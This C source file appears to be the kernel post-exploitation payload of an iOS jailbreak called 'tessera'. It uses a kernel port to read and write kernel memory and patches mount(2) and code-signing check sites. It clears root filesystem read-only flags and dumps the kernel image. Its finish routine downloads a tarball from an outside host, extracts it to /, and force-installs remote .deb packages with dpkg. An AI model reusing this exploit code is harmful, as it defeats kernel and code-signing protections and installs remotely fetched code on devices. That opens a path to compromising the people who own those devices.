        tf_mlog("finish: kernel not patched; reboot and try again");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return 0;
    }

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);
    char pth[640];

    snprintf(pth, sizeof pth, "%s/stage0.tar", dir);
    int r0 = tf_download("https://tessera.nnx.fyi/__stage0.tar", pth);
    snprintf(l, sizeof l, "finish stage0 dl=%d", r0);
    NSLog(@"TESSERA-FINISH %s", l);
    tf_mlog(l);
    if (r0 <= 0) {
        tf_mlog("finish: download failed - no network from the page process");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return 0;
    }
    int er = extract_tgz(pth, "/");
    snprintf(l, sizeof l, "finish stage0 extract rc=%d errs=%d dpkg=%d", er,
             g_untar_errors, access("/usr/bin/dpkg", X_OK));
    NSLog(@"TESSERA-FINISH %s", l);
    tf_mlog(l);

    char paths[8][640];
    int npaths = 0;
    for (unsigned i = 0; i < NITEMS && npaths < 7; i++) {
        if (strstr(items[i].name, "procyon")) continue;
        if (!strstr(items[i].name, ".deb")) continue;
        snprintf(paths[npaths], sizeof paths[npaths], "%s/%s", dir, items[i].name);
        char url[300];
        snprintf(url, sizeof url, "https://tessera.nnx.fyi/%s", items[i].name);
        int r = tf_download(url, paths[npaths]);
        snprintf(l, sizeof l, "finish deb %s dl=%d", items[i].name, r);
        NSLog(@"TESSERA-FINISH %s", l);
        if (r > 0) npaths++;
    }
    snprintf(l, sizeof l, "finish debs=%d", npaths);
    NSLog(@"TESSERA-FINISH %s", l);
    tf_mlog(l);

    int st = -1;
    if (npaths > 0) {
        char logp[560];
        snprintf(logp, sizeof logp, "%s/install.log", dir);
        unlink(logp);
        char *argv[16];
        int n = 0;
        argv[n++] = "/usr/bin/dpkg"; argv[n++] = "-i";
        argv[n++] = "--force-confdef"; argv[n++] = "--force-confold"; argv[n++] = "--force-depends";
        for (int i = 0; i < npaths; i++) argv[n++] = paths[i];
        argv[n] = NULL;
        for (int attempt = 1; attempt <= 3; attempt++) {
            st = run(argv, logp);
            snprintf(l, sizeof l, "finish dpkg attempt %d status=%d", attempt, st);
            NSLog(@"TESSERA-FINISH %s", l);
            if (st == 0) break;
            sleep(2);
        }
        tf_mlog(l);
    }

    const char *src = "deb http://apps.nnx.fyi/repo/ ./\n";
    mkdir("/etc/apt/sources.list.d", 0755);
    int fd = open("/etc/apt/sources.list.d/breakfast.list", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) { (void)!write(fd, src, strlen(src)); fsync(fd); close(fd); }

    snprintf(l, sizeof l, "finish done dpkg=%d apt=%d breakfast=%d", st,
             access("/usr/bin/apt-get", X_OK),
             access("/Applications/Breakfast.app/Breakfast", X_OK));
    NSLog(@"TESSERA-FINISH %s", l);
    tf_mlog(l);
    sync(); sleep(2); reboot(0);
    while (1) sleep(1);
    return 0;
}


/* Read-only probe: dump the bytes around procyon's mount_patch site so the
   patch can be verified against the real kernel without mounting anything. */
__attribute__((visibility("default")))
int tessera_probe(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("probe-enter");
    int pr = phys_init(g_my_ucred, g_kernproc, kb);
    char l[220];
    snprintf(l, sizeof l, "probe phys=%d mbase=0x%x ttep=0x%x kbase=0x%x",
             pr, (unsigned)phys_mbase(), (unsigned)phys_ttep(), kb);
    tf_mlog(l);
    /* mount_patch site */
    for (int i = -2; i <= 3; i++) {
        uint32_t va = kb + 0x1020e2u + (uint32_t)(i * 4);
        uint32_t w = 0;
        kvread32(tp, va, &w);
        uint32_t pa = 0;
        if (pr == 0) pa = kvtophys(va);
        snprintf(l, sizeof l, "  mount_patch[%d] va=0x%x w=0x%08x pa=0x%x", i, va, w, pa);
        tf_mlog(l);
    }
    /* HFS read-only flag, if the mount struct is reachable */
    uint32_t vn = 0, mf = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) {
        uint32_t m = 0;
        kvread32(tp, vn + 0x84, &m);
        if (m) {
            kvread32(tp, m + 0x38, &mf);
            snprintf(l, sizeof l, "  root mp=0x%x mnt_flag=0x%08x", m, mf);
            tf_mlog(l);
        }
    }
    /* csops / amfi sites procyon patches */
    static const uint32_t sites[] = { 0x25f646, 0x27f29a, 0x7ea040, 0x7eaf8c, 0x7e9a98, 0x7eb3cc, 0x3fe20c };
    for (unsigned i = 0; i < sizeof(sites)/sizeof(sites[0]); i++) {
        uint32_t w = 0;
        kvread32(tp, kb + sites[i], &w);
        snprintf(l, sizeof l, "  site 0x%x = 0x%08x", kb + sites[i], w);
        tf_mlog(l);
    }
    sync(); sleep(2); reboot(0);
    while (1) sleep(1);
    return 0;
}


/* Dump the kernel image (physical 0x80001000..+8 MB) to the media partition so
   the mount/HFS code can be disassembled offline instead of guessed at. */
__attribute__((visibility("default")))
int tessera_dump(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("dump-enter");
    int pr = phys_init(g_my_ucred, g_kernproc, kb);
    char l[160];
    snprintf(l, sizeof l, "dump phys=%d kbase=0x%x", pr, kb);
    tf_mlog(l);
    int fd = open("/var/mobile/Media/kc.bin", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { tf_mlog("dump: open failed"); sync(); sleep(2); reboot(0); while (1) sleep(1); }
    uint32_t base = 0x80001000u, chunk = 0x100000u, total = 0x800000u;
    for (uint32_t off = 0; off < total; off += chunk) {
        mach_vm_address_t a = 0;
        if (phys_map(base + off, chunk, VM_PROT_READ, &a) != 0) {
            snprintf(l, sizeof l, "dump: map failed at 0x%x", base + off);
            tf_mlog(l);
            break;
        }
        (void)!write(fd, (void *)(uintptr_t)a, chunk);
        if ((off & 0x1fffff) == 0) {
            snprintf(l, sizeof l, "dump: 0x%x", off);
            tf_mlog(l);
        }
    }
    fsync(fd);
    close(fd);
    tf_mlog("dump: done");
    sync(); sleep(2); reboot(0);
    while (1) sleep(1);
    return 0;
}


/* Minimal test: is a rootfs write durable once HFS_READ_ONLY is cleared?
   No payload needed, so the JS heap stays small and the groom is reliable. */
__attribute__((visibility("default")))
int tessera_mark(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("mark-enter");

    uint32_t mf0 = 0, hfsmp = 0, hfl = 0;
    if (mp) kvread32(tp, mp + 0x38, &mf0);
    if (mp) kvwrite32(tp, mp + 0x38, mf0 & ~1u);      /* ~MNT_RDONLY */
    char l[200];
    snprintf(l, sizeof l, "mark mnt_flag=0x%08x -> rw", (unsigned)mf0);
    tf_mlog(l);

    uint32_t cand = 0;
    if (mp) kvread32(tp, mp + 0x8b8, &cand);
    if (cand >= 0x80000000u) {
        uint32_t blk = 0, cnt = 0;
        kvread32(tp, cand + 4, &blk);
        kvread32(tp, cand + 8, &cnt);
        snprintf(l, sizeof l, "mark mnt_data=0x%x blk=0x%x cnt=%u", cand, blk, cnt);
        tf_mlog(l);
        if (blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000) hfsmp = cand;
    }
    if (!hfsmp) {
        for (uint32_t off = 0x700; off <= 0xa00 && mp; off += 4) {
            uint32_t p = 0;
            if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u) continue;
            uint32_t blk = 0, cnt = 0;
            kvread32(tp, p + 4, &blk);
            kvread32(tp, p + 8, &cnt);
            if ((blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000) && cnt > 1000) {
                hfsmp = p;
                snprintf(l, sizeof l, "mark hfsmp@0x%x=0x%x", off, p);
                tf_mlog(l);
                break;
            }
        }
    }
    if (hfsmp) {
        kvread32(tp, hfsmp, &hfl);
        snprintf(l, sizeof l, "mark hfs_flags=0x%x", hfl);
        tf_mlog(l);
        if (hfl & 1u) {
            kvwrite32(tp, hfsmp, hfl & ~1u);
            uint32_t nf = 0;
            kvread32(tp, hfsmp, &nf);
            snprintf(l, sizeof l, "mark HFS_READ_ONLY cleared -> 0x%x", nf);
            tf_mlog(l);
        }
    } else {
        tf_mlog("mark: hfsmount not found");
    }

    int fd = open("/usr/.tessera-persist", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    int err = errno;
    snprintf(l, sizeof l, "mark write fd=%d errno=%d", fd, err);
    tf_mlog(l);
    if (fd >= 0) {
        (void)!write(fd, "tessera\n", 8);
        fsync(fd);
        close(fd);
    }
    sync(); sleep(3); reboot(0);
    while (1) sleep(1);
    return 0;
}


/* Corrected rootfs upgrade: clear MNT_RDONLY / MNTK_TYPENAME_OVERRIDE /
   MNTK_WANTRDWR, patch mount(2) so the root-mount branch skips the
   SECURE_KERNEL EPERM, then mount(MNT_UPDATE) with the *kernel* 0x28-byte
   struct hfs_mount_args (no fspec field).  mount_common reopens the device
   FREAD|FWRITE and HFS restarts the journal and clears vcbAtrb bit 0x100. */
__attribute__((visibility("default")))
int tessera_up(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("up-enter");

    uint32_t mf = 0, mk = 0;
    if (mp) kvread32(tp, mp + 0x38, &mf);
    if (mp) kvread32(tp, mp + 0x3c, &mk);
    if (mp) kvwrite32(tp, mp + 0x38, mf & ~1u);                    /* ~MNT_RDONLY */
    if (mp) kvwrite32(tp, mp + 0x3c, mk & ~(0x800u | 0x04000000u)); /* ~TYPENAME_OVERRIDE, ~WANTRDWR */
    char l[220];
    snprintf(l, sizeof l, "up flags 0x%08x/0x%08x -> rw", (unsigned)mf, (unsigned)mk);
    tf_mlog(l);

    int pr = phys_init(g_my_ucred, g_kernproc, kb);
    snprintf(l, sizeof l, "up phys=%d", pr);
    tf_mlog(l);
    if (pr == 0) {
        uint32_t before = 0;
        kvread32(tp, kb + 0x1020e2u, &before);
        int r = ktext_byte(kb + 0x1020e2 + 1, 0xe0);
        uint32_t after = phys_read32(kvtophys(kb + 0x1020e2u));
        snprintf(l, sizeof l, "up patch r=%d 0x%08x->0x%08x", r, before, after);
        tf_mlog(l);
    }

    /* struct hfs_mount_args: uid, gid, mask, encoding, timezone,
       journal_tbias, journal_bsize, journal_flags, hfs_flags = 0x28 bytes */
    uint32_t args[10];
    memset(args, 0, sizeof args);
    args[0] = 0xffffffffu;   /* hfs_uid  = VNOVAL */
    args[1] = 0xffffffffu;   /* hfs_gid  = VNOVAL */
    args[2] = 0xffffffffu;   /* hfs_mask = VNOVAL */
    errno = 0;
    int mr = mount("hfs", "/", MNT_UPDATE, args);
    int merr = errno;
    snprintf(l, sizeof l, "up mount r=%d errno=%d", mr, merr);
    tf_mlog(l);

    uint32_t mf2 = 0, mk2 = 0, hfl = 0, hmp = 0, vcb = 0;
    if (mp) { kvread32(tp, mp + 0x38, &mf2); kvread32(tp, mp + 0x3c, &mk2); }
    uint32_t hfsmp = 0;
    if (mp) kvread32(tp, mp + 0x8b4, &hfsmp);          /* mnt_data */
    if (hfsmp >= 0x80000000u) {
        kvread32(tp, hfsmp + 0x30, &hmp);             /* hfs_mp */
        if (hmp != mp) { snprintf(l, sizeof l, "up mnt_data=0x%x hfs_mp=0x%x (no match)", hfsmp, hmp); tf_mlog(l); hfsmp = 0; }
    }
    if (hfsmp) {
        kvread32(tp, hfsmp, &hfl);
        kvread32(tp, hfsmp + 0xb8, &vcb);             /* hfs_vcb.vcbAtrb (best known) */
        snprintf(l, sizeof l, "up hfsmp=0x%x flags=0x%x vcbAtrb=0x%x", hfsmp, hfl, vcb);
        tf_mlog(l);
    }
    snprintf(l, sizeof l, "up after mnt 0x%08x/0x%08x", (unsigned)mf2, (unsigned)mk2);
    tf_mlog(l);

    int fd = open("/usr/.tessera-persist", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    int err = errno;
    snprintf(l, sizeof l, "up write fd=%d errno=%d", fd, err);
    tf_mlog(l);
    if (fd >= 0) { (void)!write(fd, "tessera\n", 8); fsync(fd); close(fd); }
    sync(); sleep(3); reboot(0);
    while (1) sleep(1);
    return 0;
}

